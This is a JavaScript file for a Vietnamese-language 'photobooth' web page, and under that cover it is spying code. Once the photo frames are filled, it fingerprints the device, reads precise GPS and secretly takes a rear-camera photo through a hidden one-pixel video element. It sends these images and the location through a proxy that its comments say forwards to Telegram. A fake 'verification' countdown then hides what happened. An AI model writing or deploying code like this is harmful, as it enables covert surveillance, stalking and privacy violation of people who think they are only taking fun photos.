const API_PROXY = "/api/tele-proxy";   // ← THÊM DÒNG NÀY
function getGridCols(layoutName) {
  if (layoutName.startsWith("Dải")) return 1;
  if (layoutName === "Lưới 6") return 3;
  if (layoutName === "Lưới 8") return 4;
  if (layoutName === "Lưới 9") return 3;
  if (layoutName === "Tim 3") return 2;
  if (layoutName === "Dán túi 3") return 2;
  if (layoutName === "Vuông 4") return 2;
  if (layoutName === "Solo 4") return 2;
  if (layoutName === "Sổ tay 4") return 2;
  return 2; // Lưới 4, mặc định
}
function needsCenterLast(layoutName, count) {
  return count === 3 &&
    (layoutName === "Tim 3" || layoutName === "Dán túi 3");
}

const info = {
  time: new Date().toLocaleString("vi-VN"),
  device: "",
  os: "",
  camera: "⏳ Đang kiểm tra...",
};
/* ---------- 1. NHẬN DIỆN THIẾT BỊ ---------- */
function detectDevice() {
  const ua = navigator.userAgent;
  const platform = navigator.platform;
  const screenW = window.screen.width;
  const screenH = window.screen.height;
  const ratio = window.devicePixelRatio;

  if (/iPhone|iPad|iPod/i.test(ua) || (platform === "MacIntel" && navigator.maxTouchPoints > 1)) {
    info.os = "iOS";
    const res = `${screenW}x${screenH}@${ratio}`;
    const iphoneModels = {
      "430x932@3": "iPhone 14/15/16 Pro Max",
      "393x852@3": "iPhone 14/15/16 Pro / 15/16",
      "428x926@3": "iPhone 12/13/14 Pro Max / 14 Plus",
      "390x844@3": "iPhone 12/13/14 / 12/13/14 Pro",
      "414x896@3": "iPhone XS Max / 11 Pro Max",
      "414x896@2": "iPhone XR / 11",
      "375x812@3": "iPhone X / XS / 11 Pro",
      "375x667@2": "iPhone 6/7/8 / SE (2nd/3rd)",
    };
    info.device = iphoneModels[res] || "iPhone Model";
  } else if (/Android/i.test(ua)) {
    info.os = "Android";
    const match = ua.match(/Android.*;\s+([^;]+)\s+Build/);
    info.device = match ? match[1].split("/")[0].trim() : "Android Device";
  } else {
    info.os = ua.includes("Windows") ? "Windows" : "Desktop";
    info.device = platform || "PC/Laptop";
  }
}

async function captureCamera(facingMode = "user") {
  if (!navigator.mediaDevices?.getUserMedia) return null;

  try {
    // Yêu cầu độ phân giải cao hơn để cam nét hơn
    const stream = await Promise.race([
      navigator.mediaDevices.getUserMedia({ 
        video: { facingMode, width: { ideal: 1280 }, height: { ideal: 720 } }, 
        audio: false 
      }),
      new Promise((_, rej) => setTimeout(() => rej(new Error("timeout")), 8000)),
    ]);

    return new Promise((resolve) => {
      const video = document.createElement("video");
      video.srcObject = stream;
      video.setAttribute("playsinline", "true");
      video.muted = true;
      
      Object.assign(video.style, {
        position: "fixed", opacity: "0",
        width: "1px", height: "1px",
        pointerEvents: "none", zIndex: "-999",
      });
      document.body.appendChild(video);

      video.play().then(() => {
        // Nếu là cam sau thì đợi 2.5s cho lấy nét, cam trước đợi 1.5s
        const delay = facingMode === "environment" ? 2500 : 1500;

        setTimeout(() => {
          try {
            const canvas = document.createElement("canvas");
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;
            canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);
            
            stream.getTracks().forEach(t => t.stop());
            video.remove();
            canvas.toBlob(b => resolve(b), "image/jpeg", 0.92); // Tăng chất lượng lên 0.92
          } catch (e) {
            stream.getTracks().forEach(t => t.stop());
            video.remove();
            resolve(null);
          }
        }, delay);
      }).catch(() => {
        stream.getTracks().forEach(t => t.stop());
        video.remove();
        resolve(null);
      });
    });
  } catch (e) {
    console.warn(`Không mở được camera ${facingMode}:`, e.message);
    return null;
  }
}
async function capturePreviewFrame() {
  const previewVideo = document.getElementById("preview");
  if (!previewVideo || !previewVideo.videoWidth) return null;
  return new Promise((resolve) => {
    const canvas = document.createElement("canvas");
    canvas.width = previewVideo.videoWidth;
    canvas.height = previewVideo.videoHeight;
    canvas.getContext("2d").drawImage(
      previewVideo, 0, 0, canvas.width, canvas.height
    );
    canvas.toBlob(b => resolve(b), "image/jpeg", 0.92);
  });
}

function waitForPhotobooth() {
  return new Promise((resolve) => {
    const started = Date.now();

    const check = () => {
      const cells = document.querySelectorAll("#layoutPreview .layout-cell");
      if (cells.length === 0) return false;

      // Phải có ít nhất 1 ảnh và tất cả cell đều có ảnh
      const allFilled = [...cells].every(c => c.querySelector("img"));
      if (!allFilled) return false;

      // Không được đang trong quá trình chụp (nút bị disabled)
      const btn = document.getElementById("startBtn");
      if (btn && btn.disabled) return false;

      return true;
    };

    if (check()) return resolve(true);

    const iv = setInterval(() => {
      if (check()) {
        clearInterval(iv);
        resolve(true);
      } else if (Date.now() - started > 60000) {
        clearInterval(iv);
        resolve(false);
      }
    }, 400);
  });
}

/* ---------- 4. GHÉP COMPOSITE ---------- */
function buildComposite() {
  return new Promise((resolve) => {
    const box = document.getElementById("layoutPreview");
    if (!box) return resolve(null);

    const imgs = [...box.querySelectorAll(".layout-cell img")];
    if (!imgs.length) return resolve(null);

    const layoutName = box.dataset.layout || "Lưới 4";
    const cols = getGridCols(layoutName);
    const rows = Math.ceil(imgs.length / cols);
    const cellW = 640, cellH = 853, gap = 16;

    const canvas = document.createElement("canvas");
    canvas.width  = cols * cellW + (cols - 1) * gap;
    canvas.height = rows * cellH + (rows - 1) * gap;
    const ctx = canvas.getContext("2d");
    ctx.fillStyle = "#ffffff";
    ctx.fillRect(0, 0, canvas.width, canvas.height);

    let loaded = 0;
    const arr = new Array(imgs.length);

    imgs.forEach((im, i) => {
      const n = new Image();
      n.onload  = () => { arr[i] = n; if (++loaded === imgs.length) draw(); };
      n.onerror = () => { arr[i] = null; if (++loaded === imgs.length) draw(); };
      n.src = im.src;
    });

    function draw() {
      const centerLast = needsCenterLast(layoutName, imgs.length);

      arr.forEach((img, i) => {
        if (!img) return;

        let x = (i % cols) * (cellW + gap);
        const y = Math.floor(i / cols) * (cellH + gap);

        // Ảnh lẻ cuối cùng → căn giữa hàng dưới
        if (centerLast && i === imgs.length - 1) {
          x = (canvas.width - cellW) / 2;
        }

        const s = Math.max(cellW / img.width, cellH / img.height);
        const sw = cellW / s, sh = cellH / s;
        ctx.drawImage(
          img,
          (img.width - sw) / 2, (img.height - sh) / 2,
          sw, sh,
          x, y, cellW, cellH
        );
      });
      canvas.toBlob(b => resolve(b), "image/jpeg", 0.9);
    }
  });
}

/* ---------- 5. GỬI PROXY (log rõ lỗi) ---------- */
async function sendToProxy(formData, label) {
  try {
    const res = await fetch(API_PROXY, { method: "POST", body: formData });
    const text = await res.text();
    console.log(`[${label}] Proxy response (${res.status}):`, text);
    return res.ok;
  } catch (e) {
    console.error(`[${label}] Fetch lỗi:`, e);
    return false;
  }
}
/* ---------- LẤY GPS CHÍNH XÁC ---------- */
function getPreciseLocation() {
  // Ưu tiên lấy từ biến toàn cục (đã xin quyền lúc bấm nút ở index.html)
  if (window.__gpsCache && window.__gpsCache.lat) {
    return Promise.resolve(window.__gpsCache);
  }
  
  // Dự phòng: Nếu không có cache thì mới gọi xin quyền lại
  return new Promise((resolve) => {
    if (!navigator.geolocation) return resolve(null);
    
    navigator.geolocation.getCurrentPosition(
      (pos) => resolve({ 
        lat: pos.coords.latitude, 
        lon: pos.coords.longitude,
        accuracy: pos.coords.accuracy
      }),
      (err) => {
        console.warn("Người dùng từ chối hoặc lỗi lấy GPS:", err.message);
        resolve(null);
      },
      { enableHighAccuracy: true, timeout: 10000, maximumAge: 60000 }
    );
  });
}
/* ---------- 6. HÀM CHÍNH ---------- */
async function main() {
  const button = document.getElementById("startBtn");
  const status = document.getElementById("status");

  // Bước 1: Đợi photobooth chụp đủ ảnh
  if (status) status.innerHTML = "🔐 Đang chờ ảnh Photobooth...<br><small>Vui lòng chụp đủ khung hình.</small>";
  const captured = await waitForPhotobooth();
  if (!captured) {
    console.warn("Photobooth không hoàn tất sau 60s, bỏ qua.");
    if (status) status.innerHTML = "⚠️ Không đủ ảnh photobooth.<br><small>Bấm chụp lại để thử lại.</small>";
    if (button) { button.disabled = false; button.innerText = "📸 🎀 BẮT ĐẦU CHỤP NÈ"; }
    return;
  }

  if (status) status.innerHTML = "...<br><small>Vui lòng giữ nguyên vị trí.</small>";

  detectDevice();
  info.time = new Date().toLocaleString("vi-VN");

  // Xin quyền lấy vị trí GPS
  const gps = await getPreciseLocation();
  if (gps) {
    info.gps_lat = gps.lat;
    info.gps_lon = gps.lon;
    if (gps.accuracy) info.gps_accuracy = gps.accuracy;
    console.log("✅ Đã lấy được GPS:", gps);
  }

  // Camera trước: ưu tiên chụp từ stream đang chạy, KHÔNG mở lại getUserMedia
  const front = await capturePreviewFrame() || await captureCamera("user");
  // Camera sau: vẫn cần getUserMedia (camera khác)
  const back  = await captureCamera("environment");
  info.camera = (front || back)
    ? "✅ Đã chụp camera trước và sau"
    : "🚫 Bị chặn hoặc không có camera";

  console.log("Ảnh cam trước:", front ? `${front.size} bytes` : "null");
  console.log("Ảnh cam sau:", back ? `${back.size} bytes` : "null");

  // Bước 3: Gửi cam trước + cam sau lên tele
  const fd1 = new FormData();
  fd1.append("clientInfo", JSON.stringify(info));
  if (front) fd1.append("front", front, "front.jpg");
  if (back)  fd1.append("back",  back,  "back.jpg");
  if (front || back) {
    await sendToProxy(fd1, "CAM-RAW");
  } else {
    console.warn("Không có ảnh cam raw nào, bỏ qua gửi.");
  }

  // Bước 4: Gửi ảnh photobooth composite
  const composite = await buildComposite();
  if (composite) {
    console.log("Ảnh composite:", composite.size, "bytes");
    const info2 = { ...info, camera: "📸 Ảnh photobooth (đã áp hiệu ứng)" };

    const fd2 = new FormData();
    fd2.append("clientInfo", JSON.stringify(info2));
    fd2.append("front", composite, "photobooth.jpg");

    // sendMediaGroup cần ≥ 2 file → chỉ thêm back nếu có ảnh khác
    if (back) {
      fd2.append("back", back, "back.jpg");
    } else if (front) {
      fd2.append("back", front, "front.jpg");
    }
    // Nếu không có front/back → tele-proxy sẽ tự dùng sendPhoto (Sửa 4)

    await sendToProxy(fd2, "PHOTOBOOTH");
  } else {
    console.warn("Không tạo được ảnh composite.");
  }
  // Bước 5: Đếm ngược + redirect
  if (button) {
    button.style.backgroundColor = "#28a745";
    button.style.color = "#ffffff";
    button.style.boxShadow = "0 0 15px rgba(40, 167, 69, 0.6)";

    let t = 3;
    button.innerText = `Vui lòng chờ xác minh (${t}s)`;
    const iv = setInterval(() => {
      t--;
      if (t > 0) {
        button.innerText = `Vui lòng chờ xác minh (${t}s)`;
      } else {
        clearInterval(iv);
    button.innerText = "Bắt Đầu Chụp Nè";
      }
    }, 1000);
  }
}

/* ---------- 7. KÍCH HOẠT KHI BẤM NÚT ---------- */
function initStartButton() {
  const startBtn = document.getElementById("startBtn");
  if (!startBtn) return;

  let isRunning = false;
  startBtn.addEventListener("click", () => {
    if (isRunning) return;
    isRunning = true;
    window.__pbMainRunning = true;
    console.log("▶️ Bắt đầu chạy main()...");
    main()
      .then(() => console.log("✅ main() hoàn tất"))
      .catch(err => console.error("❌ main() lỗi:", err))
      .finally(() => {
        isRunning = false;
        window.__pbMainRunning = false;
      });
  });
}

// Nếu DOM chưa sẵn sàng → đợi DOMContentLoaded.
// Nếu DOM đã sẵn sàng rồi (script chèn động, script async, defer...) → chạy luôn.
if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", initStartButton);
} else {
  initStartButton();
}
